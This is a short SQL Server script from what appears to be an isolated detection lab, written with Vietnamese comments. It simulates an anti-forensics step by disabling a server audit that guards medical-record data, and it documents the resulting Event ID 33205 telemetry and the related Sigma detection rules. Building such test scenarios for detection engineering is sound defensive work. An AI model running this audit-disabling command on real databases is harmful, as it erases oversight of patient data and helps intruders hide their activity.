-- disable_sql_audit_33205.sql - Kich ban 3, pha P5: tat SQL Server Audit (anti-forensics). Lab co lap.
-- MITRE: T1685 (ATT&CK v19; ban cu la T1562.001). Tien de: phien da o quyen sysadmin (P2).
-- Phai chay cuoi cung: P4 can audit con bat moi co ground truth. Lenh tat audit tu sinh 33205.
-- Telemetry: Event ID 33205, action_id = AL, class_type = A, object_name = Audit_BaoVeDuLieuBenhAn_TT13.
-- Provenance phat hien tamper: Microsoft Learn + SigmaHQ "MSSQL Disable Audit Settings". Xem docs/PROVENANCE_detection_rules.md.

SELECT SYSUTCDATETIME() AS P5_BatDau;
GO

-- ALTER SERVER AUDIT phai chay trong master, neu khong se bao Msg 33074.
USE master;
GO

-- Tat Server Audit (SC3-V4 bat, muc critical)
ALTER SERVER AUDIT [Audit_BaoVeDuLieuBenhAn_TT13] WITH (STATE = OFF);
GO
-- Cho 1 giay de moc KetThuc khong trung moc BatDau: lenh tat audit chay nhanh hon mot nhip dong ho.
WAITFOR DELAY '00:00:01';
GO

SELECT SYSUTCDATETIME() AS P5_KetThuc;
GO
